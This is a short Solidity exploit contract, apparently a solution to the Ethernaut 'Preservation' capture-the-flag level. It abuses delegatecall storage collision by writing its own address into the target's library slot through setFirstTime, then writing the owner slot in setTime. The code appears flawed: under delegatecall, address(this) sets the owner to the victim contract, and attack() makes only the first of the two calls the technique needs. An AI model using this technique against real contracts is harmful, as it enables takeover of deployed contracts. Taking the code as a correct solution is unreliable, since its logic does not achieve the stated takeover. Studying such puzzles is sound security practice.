// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import "./Level16_Preservation.sol";

contract Attacker {
    address public a1;
    address public a2;
    address public owner;
    Preservation public impl;

    constructor(address _address) {
        impl = Preservation(_address);
    }

    function attack() public {
        uint256 time = uint256(uint160(address(this)));
        impl.setFirstTime(time);
    }

    function setTime(uint256 _time) public {
        owner = address(this);
    }
}
